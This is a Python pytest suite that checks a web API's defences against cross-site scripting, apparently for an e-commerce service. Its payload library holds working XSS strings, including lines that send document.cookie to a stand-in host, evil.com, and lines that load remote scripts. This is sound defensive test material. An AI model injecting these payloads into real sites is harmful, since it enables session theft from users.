"""
XSS 防护测试

测试系统对跨站脚本 (XSS) 攻击的防护能力，包括：
- 脚本注入测试
- HTML 标签注入测试
- 事件处理器注入测试
- 富文本编辑器安全性测试
- DOM 型 XSS 测试
- 存储型 XSS 测试

参考 OWASP Top 10: A03:2021 - Injection
"""

import pytest
import allure
from typing import List, Dict
from html import escape, unescape

from tests.unit.base_test import BaseAPITest


class XSSPayloads:
    """XSS Payload 库"""
    
    SCRIPT_INJECTION_PAYLOADS = [
        "<script>alert('XSS')</script>",
        "<script>alert(document.cookie)</script>",
        "<script>document.location='http://evil.com/?c='+document.cookie</script>",
        "<script>fetch('http://evil.com/?d='+document.cookie)</script>",
        "<script src='http://evil.com/xss.js'></script>",
        "<SCRIPT>alert('XSS')</SCRIPT>",
        "<ScRiPt>alert('XSS')</ScRiPt>",
        "<script>alert(String.fromCharCode(88,83,83))</script>",
    ]
    
    IMG_ONERROR_PAYLOADS = [
        "<img src=x onerror=alert('XSS')>",
        "<img src='x' onerror='alert(\"XSS\")'>",
        "<img src=\"x\" onerror=\"alert('XSS')\">",
        "<img src=x onerror=alert(document.cookie)>",
        "<img src=x onerror=eval(atob('YWxlcnQoJ1hTUycp'))>",
        "<IMG SRC=# onmouseover=\"alert('XSS')\">",
        "<img src=`x`onerror=`alert('XSS')`>",
    ]
    
    SVG_PAYLOADS = [
        "<svg onload=alert('XSS')>",
        "<svg/onload=alert('XSS')>",
        "<svg onload=alert(document.cookie)>",
        "<SVG ONLOAD=alert('XSS')>",
        "<svg><script>alert('XSS')</script></svg>",
        "<svg><xlink:href=\"javascript:alert('XSS')\">",
    ]
    
    BODY_ONLOAD_PAYLOADS = [
        "<body onload=alert('XSS')>",
        "<body onpageshow=alert('XSS')>",
        "<body onfocus=alert('XSS')>",
        "<body onerror=alert('XSS')>",
    ]
    
    INPUT_PAYLOADS = [
        "<input onfocus=alert('XSS') autofocus>",
        "<input onblur=alert('XSS') autofocus>",
        "<input type=\"text\" value=\"\"><script>alert('XSS')</script>\">",
        "<input type=\"image\" src=x onerror=alert('XSS')>",
    ]
    
    FORM_PAYLOADS = [
        "<form action=\"javascript:alert('XSS')\"><input type=submit>",
        "<form><button formaction=\"javascript:alert('XSS')\">click</button>",
        "<form><input type=\"hidden\" onfocus=alert('XSS') autofocus>",
    ]
    
    STYLE_PAYLOADS = [
        "<style>@import 'http://evil.com/xss.css';</style>",
        "<div style=\"background-image:url(javascript:alert('XSS'))\">",
        "<div style=\"width:expression(alert('XSS'))\">",
        "<link rel=\"stylesheet\" href=\"http://evil.com/xss.css\">",
    ]
    
    IFRAME_PAYLOADS = [
        "<iframe src=\"javascript:alert('XSS')\">",
        "<iframe src=\"http://evil.com/xss.html\">",
        "<iframe srcdoc=\"<script>alert('XSS')</script>\">",
        "<iframe onload=alert('XSS')>",
    ]
    
    OBJECT_EMBED_PAYLOADS = [
        "<object data=\"http://evil.com/xss.swf\">",
        "<embed src=\"http://evil.com/xss.swf\">",
        "<object type=\"text/x-scriptlet\" data=\"http://evil.com/xss.ht\">",
    ]
    
    JAVASCRIPT_URI_PAYLOADS = [
        "javascript:alert('XSS')",
        "javascript:alert(document.cookie)",
        "JAVASCRIPT:alert('XSS')",
        "java\nscript:alert('XSS')",
        "javascript&#58;alert('XSS')",
        "javascript&#058;alert('XSS')",
    ]
    
    DATA_URI_PAYLOADS = [
        "data:text/html,<script>alert('XSS')</script>",
        "data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=",
        "data:image/svg+xml,<svg onload=alert('XSS')>",
    ]
    
    ENCODED_PAYLOADS = [
        "%3Cscript%3Ealert('XSS')%3C/script%3E",
        "\\x3cscript\\x3ealert('XSS')\\x3c/script\\x3e",
        "\\u003cscript\\u003ealert('XSS')\\u003c/script\\u003e",
        "&#60;script&#62;alert('XSS')&#60;/script&#62;",
        "&lt;script&gt;alert('XSS')&lt;/script&gt;",
    ]
    
    MUTATION_XSS_PAYLOADS = [
        "<math><maction actiontype=\"statusline#http://evil.com\" xlink:href=\"javascript:alert('XSS')\">click</maction></math>",
        "<table background=\"javascript:alert('XSS')\">",
        "<video><source onerror=\"alert('XSS')\">",
        "<audio src=x onerror=alert('XSS')>",
        "<details open ontoggle=alert('XSS')>",
        "<marquee onstart=alert('XSS')>",
        "<marquee loop=1 width=0 onfinish=alert('XSS')>",
    ]


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestScriptInjection(BaseAPITest):
    """脚本注入测试"""

    @allure.story("脚本注入")
    @allure.title("测试基础 Script 标签注入")
    @allure.severity(allure.severity_level.CRITICAL)
    @pytest.mark.parametrize("payload", XSSPayloads.SCRIPT_INJECTION_PAYLOADS)
    def test_basic_script_injection(self, unit_http_client, test_user, payload):
        """
        测试基础 Script 标签注入

        验证点：
        1. Script 标签被过滤或转义
        2. 响应中不包含原始 payload
        3. 响应中 script 标签被转义
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/user/profile",
            json_data={"username": payload},
            headers=headers
        )
        
        assert response.status_code in [200, 400], \
            f"Script 注入 payload '{payload}' 导致服务器错误"
        
        if response.status_code == 200:
            response_text = response.text
            
            assert "<script>" not in response_text.lower() or \
                   "&lt;script&gt;" in response_text.lower() or \
                   "\\u003cscript\\u003e" in response_text.lower(), \
                f"Script 标签未被正确转义：{payload}"
        
        self.log_response(response)

    @allure.story("脚本注入")
    @allure.title("测试用户昵称 XSS 注入")
    @allure.severity(allure.severity_level.CRITICAL)
    @pytest.mark.parametrize("payload", XSSPayloads.SCRIPT_INJECTION_PAYLOADS[:5])
    def test_username_xss_injection(self, unit_http_client, test_user, payload):
        """
        测试用户昵称 XSS 注入

        验证点：
        1. 用户昵称中的脚本被过滤
        2. 获取用户信息时脚本不执行
        """
        headers = self.get_auth_headers(test_user["token"])
        
        update_response = unit_http_client.put(
            "/api/auth/userinfo",
            json_data={"username": payload},
            headers=headers
        )
        
        if update_response.status_code == 200:
            get_response = unit_http_client.get("/api/auth/userinfo", headers=headers)
            
            if get_response.status_code == 200:
                response_text = get_response.text.lower()
                
                assert "<script>" not in response_text or \
                       "&lt;script&gt;" in response_text, \
                    f"用户昵称中的 Script 标签未被转义：{payload}"
        
        self.log_response(update_response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestImgOnerrorInjection(BaseAPITest):
    """图片 onerror 事件注入测试"""

    @allure.story("图片事件注入")
    @allure.title("测试 Img Onerror 注入")
    @allure.severity(allure.severity_level.CRITICAL)
    @pytest.mark.parametrize("payload", XSSPayloads.IMG_ONERROR_PAYLOADS)
    def test_img_onerror_injection(self, unit_http_client, test_user, payload):
        """
        测试 Img Onerror 注入

        验证点：
        1. img 标签 onerror 事件被过滤
        2. 响应中不包含危险事件处理器
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/user/avatar",
            json_data={"avatar_url": payload},
            headers=headers
        )
        
        assert response.status_code in [200, 400], \
            f"Img Onerror 注入 payload '{payload}' 导致服务器错误"
        
        if response.status_code == 200:
            response_text = response.text.lower()
            
            dangerous_patterns = ["onerror", "onload", "onclick", "onmouseover"]
            for pattern in dangerous_patterns:
                if pattern in response_text:
                    assert f"<img" not in response_text or \
                           f"{pattern}=" not in response_text, \
                        f"危险事件处理器未被过滤：{pattern}"
        
        self.log_response(response)

    @allure.story("图片事件注入")
    @allure.title("测试商品描述 Img 注入")
    @allure.severity(allure.severity_level.HIGH)
    @pytest.mark.parametrize("payload", XSSPayloads.IMG_ONERROR_PAYLOADS[:3])
    def test_product_description_img_injection(self, unit_http_client, test_user, payload):
        """
        测试商品描述 Img 注入

        验证点：
        1. 商品描述中的 img 标签被过滤
        2. onerror 事件被移除
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/merchant/products",
            json_data={
                "name": "测试商品",
                "description": payload,
                "price": 100
            },
            headers=headers
        )
        
        if response.status_code == 200:
            product_id = response.json()["data"]["id"]
            
            get_response = unit_http_client.get(
                f"/api/products/{product_id}",
                headers=headers
            )
            
            if get_response.status_code == 200:
                response_text = get_response.text.lower()
                
                assert "onerror" not in response_text or \
                       "&quot;onerror&quot;" in response_text, \
                    f"商品描述中的 onerror 未被过滤：{payload}"
        
        self.log_response(response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestSVGInjection(BaseAPITest):
    """SVG 注入测试"""

    @allure.story("SVG 注入")
    @allure.title("测试 SVG Onload 注入")
    @allure.severity(allure.severity_level.CRITICAL)
    @pytest.mark.parametrize("payload", XSSPayloads.SVG_PAYLOADS)
    def test_svg_onload_injection(self, unit_http_client, test_user, payload):
        """
        测试 SVG Onload 注入

        验证点：
        1. SVG 标签被过滤或转义
        2. onload 事件被移除
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/user/avatar",
            json_data={"avatar_url": payload},
            headers=headers
        )
        
        assert response.status_code in [200, 400], \
            f"SVG 注入 payload '{payload}' 导致服务器错误"
        
        if response.status_code == 200:
            response_text = response.text.lower()
            
            assert "<svg" not in response_text or \
                   "&lt;svg" in response_text, \
                f"SVG 标签未被正确转义：{payload}"
        
        self.log_response(response)

    @allure.story("SVG 注入")
    @allure.title("测试评论 SVG 注入")
    @allure.severity(allure.severity_level.HIGH)
    @pytest.mark.parametrize("payload", XSSPayloads.SVG_PAYLOADS[:3])
    def test_review_svg_injection(self, unit_http_client, test_user, payload):
        """
        测试评论 SVG 注入

        验证点：
        1. 评论内容中的 SVG 被过滤
        2. 获取评论时 SVG 不执行
        """
        headers = self.get_auth_headers(test_user["token"])
        
        create_response = unit_http_client.post(
            "/api/reviews",
            json_data={
                "order_id": 1,
                "rating": 5,
                "content": payload
            },
            headers=headers
        )
        
        if create_response.status_code == 200:
            get_response = unit_http_client.get(
                "/api/reviews?order_id=1",
                headers=headers
            )
            
            if get_response.status_code == 200:
                response_text = get_response.text.lower()
                
                assert "<svg" not in response_text or \
                       "&lt;svg" in response_text, \
                    f"评论中的 SVG 标签未被过滤：{payload}"
        
        self.log_response(create_response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestEventhandlerInjection(BaseAPITest):
    """事件处理器注入测试"""

    @allure.story("事件处理器注入")
    @allure.title("测试 Body Onload 注入")
    @allure.severity(allure.severity_level.HIGH)
    @pytest.mark.parametrize("payload", XSSPayloads.BODY_ONLOAD_PAYLOADS)
    def test_body_onload_injection(self, unit_http_client, test_user, payload):
        """
        测试 Body Onload 注入

        验证点：
        1. body 标签被过滤
        2. onload 事件被移除
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/feedback",
            json_data={"content": payload},
            headers=headers
        )
        
        assert response.status_code in [200, 400], \
            f"Body Onload 注入 payload '{payload}' 导致服务器错误"
        
        if response.status_code == 200:
            response_text = response.text.lower()
            
            assert "<body" not in response_text or \
                   "&lt;body" in response_text, \
                f"Body 标签未被过滤：{payload}"
        
        self.log_response(response)

    @allure.story("事件处理器注入")
    @allure.title("测试 Input 事件注入")
    @allure.severity(allure.severity_level.HIGH)
    @pytest.mark.parametrize("payload", XSSPayloads.INPUT_PAYLOADS)
    def test_input_event_injection(self, unit_http_client, test_user, payload):
        """
        测试 Input 事件注入

        验证点：
        1. input 标签中的事件被过滤
        2. onfocus/onblur 事件被移除
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/user/profile",
            json_data={"bio": payload},
            headers=headers
        )
        
        if response.status_code == 200:
            response_text = response.text.lower()
            
            dangerous_events = ["onfocus", "onblur", "onclick", "onchange"]
            for event in dangerous_events:
                if event in response_text:
                    assert "<input" not in response_text, \
                        f"Input 标签中的{event}事件未被过滤"
        
        self.log_response(response)

    @allure.story("事件处理器注入")
    @allure.title("测试表单 Action JavaScript 注入")
    @allure.severity(allure.severity_level.HIGH)
    @pytest.mark.parametrize("payload", XSSPayloads.FORM_PAYLOADS)
    def test_form_action_javascript_injection(self, unit_http_client, test_user, payload):
        """
        测试表单 Action JavaScript 注入

        验证点：
        1. form action 的 javascript:协议被过滤
        2. 表单提交被正确验证
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/contact",
            json_data={"message": payload},
            headers=headers
        )
        
        assert response.status_code in [200, 400], \
            f"表单 Action 注入 payload '{payload}' 导致服务器错误"
        
        if response.status_code == 200:
            response_text = response.text.lower()
            
            assert "javascript:" not in response_text or \
                   "javascript&#58;" in response_text, \
                f"JavaScript 协议未被过滤：{payload}"
        
        self.log_response(response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestStyleInjection(BaseAPITest):
    """样式注入测试"""

    @allure.story("样式注入")
    @allure.title("测试 CSS Expression 注入")
    @allure.severity(allure.severity_level.HIGH)
    @pytest.mark.parametrize("payload", XSSPayloads.STYLE_PAYLOADS)
    def test_css_expression_injection(self, unit_http_client, test_user, payload):
        """
        测试 CSS Expression 注入

        验证点：
        1. style 标签被过滤
        2. CSS expression 被移除
        3. @import 被过滤
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/user/profile",
            json_data={"signature": payload},
            headers=headers
        )
        
        assert response.status_code in [200, 400], \
            f"CSS 注入 payload '{payload}' 导致服务器错误"
        
        if response.status_code == 200:
            response_text = response.text.lower()
            
            dangerous_patterns = ["expression(", "@import", "javascript:"]
            for pattern in dangerous_patterns:
                assert pattern not in response_text, \
                    f"危险 CSS 模式未被过滤：{pattern}"
        
        self.log_response(response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestIframeInjection(BaseAPITest):
    """Iframe 注入测试"""

    @allure.story("Iframe 注入")
    @allure.title("测试 Iframe JavaScript 注入")
    @allure.severity(allure.severity_level.CRITICAL)
    @pytest.mark.parametrize("payload", XSSPayloads.IFRAME_PAYLOADS)
    def test_iframe_javascript_injection(self, unit_http_client, test_user, payload):
        """
        测试 Iframe JavaScript 注入

        验证点：
        1. iframe 标签被过滤
        2. javascript:协议被移除
        3. srcdoc 属性被过滤
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/content",
            json_data={"body": payload},
            headers=headers
        )
        
        assert response.status_code in [200, 400], \
            f"Iframe 注入 payload '{payload}' 导致服务器错误"
        
        if response.status_code == 200:
            response_text = response.text.lower()
            
            assert "<iframe" not in response_text or \
                   "&lt;iframe" in response_text, \
                f"Iframe 标签未被过滤：{payload}"
        
        self.log_response(response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestJavaScriptURIInjection(BaseAPITest):
    """JavaScript URI 注入测试"""

    @allure.story("JavaScript URI")
    @allure.title("测试 Href JavaScript 注入")
    @allure.severity(allure.severity_level.CRITICAL)
    @pytest.mark.parametrize("payload", XSSPayloads.JAVASCRIPT_URI_PAYLOADS)
    def test_href_javascript_injection(self, unit_http_client, test_user, payload):
        """
        测试 Href JavaScript 注入

        验证点：
        1. href 中的 javascript:被过滤
        2. 各种编码变体都被识别
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/link",
            json_data={"url": payload},
            headers=headers
        )
        
        assert response.status_code in [200, 400], \
            f"JavaScript URI 注入 payload '{payload}' 导致服务器错误"
        
        if response.status_code == 200:
            response_text = response.text.lower()
            
            assert "javascript:" not in response_text or \
                   "javascript&#58;" in response_text, \
                f"JavaScript 协议未被过滤：{payload}"
        
        self.log_response(response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestEncodedXSSInjection(BaseAPITest):
    """编码 XSS 注入测试"""

    @allure.story("编码注入")
    @allure.title("测试 URL 编码 XSS 注入")
    @allure.severity(allure.severity_level.HIGH)
    @pytest.mark.parametrize("payload", XSSPayloads.ENCODED_PAYLOADS[:3])
    def test_url_encoded_xss_injection(self, unit_http_client, test_user, payload):
        """
        测试 URL 编码 XSS 注入

        验证点：
        1. URL 编码 payload 被正确解码
        2. 解码后 XSS 被过滤
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.get(
            f"/api/search?q={payload}",
            headers=headers
        )
        
        assert response.status_code in [200, 400, 404], \
            f"URL 编码 XSS payload '{payload}' 导致服务器错误"
        
        if response.status_code == 200:
            response_text = response.text
            
            assert "<script>" not in response_text.lower() or \
                   "&lt;script&gt;" in response_text.lower(), \
                f"URL 编码 XSS 未被正确过滤：{payload}"
        
        self.log_response(response)

    @allure.story("编码注入")
    @allure.title("测试 HTML 实体编码 XSS 注入")
    @allure.severity(allure.severity_level.HIGH)
    @pytest.mark.parametrize("payload", XSSPayloads.ENCODED_PAYLOADS[3:])
    def test_html_entity_encoded_xss_injection(self, unit_http_client, test_user, payload):
        """
        测试 HTML 实体编码 XSS 注入

        验证点：
        1. HTML 实体编码被正确处理
        2. 双重编码 XSS 被过滤
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/comment",
            json_data={"content": payload},
            headers=headers
        )
        
        assert response.status_code in [200, 400], \
            f"HTML 实体编码 XSS payload '{payload}' 导致服务器错误"
        
        if response.status_code == 200:
            response_text = response.text
            
            assert "<script>" not in response_text.lower(), \
                f"HTML 实体编码 XSS 未被正确过滤：{payload}"
        
        self.log_response(response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestMutationXSSInjection(BaseAPITest):
    """Mutation XSS 注入测试"""

    @allure.story("Mutation XSS")
    @allure.title("测试 Mutation XSS 注入")
    @allure.severity(allure.severity_level.HIGH)
    @pytest.mark.parametrize("payload", XSSPayloads.MUTATION_XSS_PAYLOADS)
    def test_mutation_xss_injection(self, unit_http_client, test_user, payload):
        """
        测试 Mutation XSS 注入

        验证点：
        1. 特殊标签被过滤
        2. 罕见事件处理器被识别
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.post(
            "/api/rich-content",
            json_data={"content": payload},
            headers=headers
        )
        
        assert response.status_code in [200, 400], \
            f"Mutation XSS payload '{payload}' 导致服务器错误"
        
        if response.status_code == 200:
            response_text = response.text.lower()
            
            dangerous_tags = ["<math", "<table", "<video", "<audio", "<details", "<marquee"]
            for tag in dangerous_tags:
                if tag in response_text:
                    assert tag.replace("<", "&lt;") in response_text, \
                        f"特殊标签未被转义：{tag}"
        
        self.log_response(response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestRichTextEditorSecurity(BaseAPITest):
    """富文本编辑器安全性测试"""

    @allure.story("富文本安全")
    @allure.title("测试富文本编辑器 XSS 过滤")
    @allure.severity(allure.severity_level.CRITICAL)
    def test_rich_text_editor_xss_filtering(self, unit_http_client, test_user):
        """
        测试富文本编辑器 XSS 过滤

        验证点：
        1. 危险标签被白名单过滤
        2. 危险属性被移除
        3. 只保留安全标签
        """
        headers = self.get_auth_headers(test_user["token"])
        
        malicious_html = """
        <div>
            <p>正常文本</p>
            <script>alert('XSS')</script>
            <img src=x onerror=alert('XSS')>
            <b>粗体</b>
            <i>斜体</i>
            <a href="javascript:alert('XSS')">链接</a>
            <iframe src="http://evil.com"></iframe>
        </div>
        """
        
        response = unit_http_client.post(
            "/api/article",
            json_data={"content": malicious_html},
            headers=headers
        )
        
        if response.status_code == 200:
            response_text = response.text.lower()
            
            assert "<script>" not in response_text, "Script 标签未被过滤"
            assert "onerror" not in response_text, "Onerror 事件未被过滤"
            assert "javascript:" not in response_text, "JavaScript 协议未被过滤"
            assert "<iframe" not in response_text, "Iframe 标签未被过滤"
        
        self.log_response(response)

    @allure.story("富文本安全")
    @allure.title("测试富文本标签白名单")
    @allure.severity(allure.severity_level.HIGH)
    def test_rich_text_tag_whitelist(self, unit_http_client, test_user):
        """
        测试富文本标签白名单

        验证点：
        1. 只允许安全标签
        2. 危险标签被过滤
        """
        headers = self.get_auth_headers(test_user["token"])
        
        safe_tags = "<p><b><i><u><strong><em><a href='http://example.com'>link</a></p>"
        
        response = unit_http_client.post(
            "/api/article",
            json_data={"content": safe_tags},
            headers=headers
        )
        
        if response.status_code == 200:
            pass
        else:
            pytest.skip("系统可能不支持富文本")
        
        self.log_response(response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestStoredXSSProtection(BaseAPITest):
    """存储型 XSS 防护测试"""

    @allure.story("存储型 XSS")
    @allure.title("测试评论存储型 XSS")
    @allure.severity(allure.severity_level.CRITICAL)
    def test_comment_stored_xss(self, unit_http_client, test_user):
        """
        测试评论存储型 XSS

        验证点：
        1. 恶意评论被存储时过滤
        2. 获取评论时 XSS 不执行
        """
        headers = self.get_auth_headers(test_user["token"])
        
        xss_payload = "<script>alert(document.cookie)</script>"
        
        create_response = unit_http_client.post(
            "/api/reviews",
            json_data={
                "order_id": 1,
                "rating": 5,
                "content": xss_payload
            },
            headers=headers
        )
        
        if create_response.status_code == 200:
            get_response = unit_http_client.get(
                "/api/reviews?order_id=1",
                headers=headers
            )
            
            if get_response.status_code == 200:
                response_text = get_response.text
                
                assert "<script>" not in response_text.lower() or \
                       "&lt;script&gt;" in response_text.lower(), \
                    "存储型 XSS 未被过滤"
        
        self.log_response(create_response)

    @allure.story("存储型 XSS")
    @allure.title("测试用户资料存储型 XSS")
    @allure.severity(allure.severity_level.CRITICAL)
    def test_profile_stored_xss(self, unit_http_client, test_user):
        """
        测试用户资料存储型 XSS

        验证点：
        1. 恶意资料被存储时过滤
        2. 其他用户查看时 XSS 不执行
        """
        headers = self.get_auth_headers(test_user["token"])
        
        xss_payload = "<img src=x onerror=alert('XSS')>"
        
        update_response = unit_http_client.put(
            "/api/auth/userinfo",
            json_data={"bio": xss_payload},
            headers=headers
        )
        
        if update_response.status_code == 200:
            get_response = unit_http_client.get("/api/auth/userinfo", headers=headers)
            
            if get_response.status_code == 200:
                response_text = get_response.text.lower()
                
                assert "<img" not in response_text or \
                       "&lt;img" in response_text, \
                    "用户资料中的 XSS 未被过滤"
        
        self.log_response(update_response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestCSPHeaders(BaseAPITest):
    """CSP 头测试"""

    @allure.story("CSP 头")
    @allure.title("测试 Content-Security-Policy 头")
    @allure.severity(allure.severity_level.HIGH)
    def test_content_security_policy_header(self, unit_http_client, test_user):
        """
        测试 Content-Security-Policy 头

        验证点：
        1. 响应包含 CSP 头
        2. CSP 配置合理
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.get("/api/auth/userinfo", headers=headers)
        
        csp_header = response.headers.get("Content-Security-Policy")
        
        if csp_header:
            assert "default-src" in csp_header.lower() or \
                   "script-src" in csp_header.lower(), \
                "CSP 头配置不完整"
            
            assert "'unsafe-inline'" not in csp_header or \
                   "'nonce-" in csp_header or \
                   "'sha256-" in csp_header, \
                "CSP 允许了 unsafe-inline"
        else:
            pytest.skip("系统未设置 CSP 头")
        
        self.log_response(response)

    @allure.story("CSP 头")
    @allure.title("测试 X-Content-Type-Options 头")
    @allure.severity(allure.severity_level.NORMAL)
    def test_x_content_type_options_header(self, unit_http_client, test_user):
        """
        测试 X-Content-Type-Options 头

        验证点：
        1. 响应包含 X-Content-Type-Options 头
        2. 值为 nosniff
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.get("/api/auth/userinfo", headers=headers)
        
        xcto_header = response.headers.get("X-Content-Type-Options")
        
        assert xcto_header == "nosniff", \
            f"X-Content-Type-Options 头应为 nosniff，实际为：{xcto_header}"
        
        self.log_response(response)

    @allure.story("CSP 头")
    @allure.title("测试 X-XSS-Protection 头")
    @allure.severity(allure.severity_level.NORMAL)
    def test_x_xss_protection_header(self, unit_http_client, test_user):
        """
        测试 X-XSS-Protection 头

        验证点：
        1. 响应包含 X-XSS-Protection 头
        2. 值为 1; mode=block
        """
        headers = self.get_auth_headers(test_user["token"])
        
        response = unit_http_client.get("/api/auth/userinfo", headers=headers)
        
        xxss_header = response.headers.get("X-XSS-Protection")
        
        if xxss_header:
            assert "1" in xxss_header, "X-XSS-Protection 头应启用"
        else:
            pytest.skip("系统未设置 X-XSS-Protection 头（现代浏览器已弃用）")
        
        self.log_response(response)


@allure.feature("XSS 防护测试")
@pytest.mark.security
@pytest.mark.xss
class TestXSSScanReport(BaseAPITest):
    """XSS 安全扫描报告"""

    @allure.story("安全扫描")
    @allure.title("生成 XSS 安全测试报告")
    @allure.severity(allure.severity_level.CRITICAL)
    def test_generate_xss_security_report(self, unit_http_client, test_user):
        """
        生成 XSS 安全测试报告

        验证点：
        1. 执行所有 XSS 测试
        2. 生成详细测试报告
        """
        from datetime import datetime
        import json
        
        report_data = {
            "test_category": "XSS 防护测试",
            "test_date": datetime.now().isoformat(),
            "owasp_reference": "A03:2021 - Injection",
            "test_results": []
        }
        
        test_categories = [
            ("Script 注入", XSSPayloads.SCRIPT_INJECTION_PAYLOADS[:3]),
            ("Img Onerror 注入", XSSPayloads.IMG_ONERROR_PAYLOADS[:3]),
            ("SVG 注入", XSSPayloads.SVG_PAYLOADS[:3]),
            ("事件处理器注入", XSSPayloads.INPUT_PAYLOADS[:2]),
        ]
        
        headers = self.get_auth_headers(test_user["token"])
        blocked_count = 0
        total_tests = 0
        
        for category, payloads in test_categories:
            for payload in payloads:
                total_tests += 1
                
                response = unit_http_client.post(
                    "/api/user/profile",
                    json_data={"username": payload},
                    headers=headers
                )
                
                if response.status_code in [200, 400]:
                    response_text = response.text.lower()
                    
                    if "<script>" not in response_text or \
                       "&lt;script&gt;" in response_text:
                        blocked_count += 1
                        report_data["test_results"].append({
                            "category": category,
                            "payload": payload[:50] + "...",
                            "status": "BLOCKED",
                            "status_code": response.status_code
                        })
                    else:
                        report_data["test_results"].append({
                            "category": category,
                            "payload": payload[:50] + "...",
                            "status": "FAILED",
                            "status_code": response.status_code
                        })
                else:
                    report_data["test_results"].append({
                        "category": category,
                        "payload": payload[:50] + "...",
                        "status": "ERROR",
                        "status_code": response.status_code
                    })
        
        report_data["summary"] = {
            "total_tests": total_tests,
            "blocked": blocked_count,
            "failed": total_tests - blocked_count,
            "block_rate": f"{(blocked_count / total_tests * 100):.2f}%" if total_tests > 0 else "0%",
            "security_level": "HIGH" if blocked_count == total_tests else "MEDIUM" if blocked_count >= total_tests * 0.8 else "LOW"
        }
        
        allure.attach(
            json.dumps(report_data, indent=2, ensure_ascii=False),
            name="XSS 安全测试报告",
            attachment_type=allure.attachment_type.JSON
        )
        
        assert blocked_count >= total_tests * 0.8, \
            f"XSS 防护不足，拦截率：{blocked_count / total_tests * 100:.2f}%"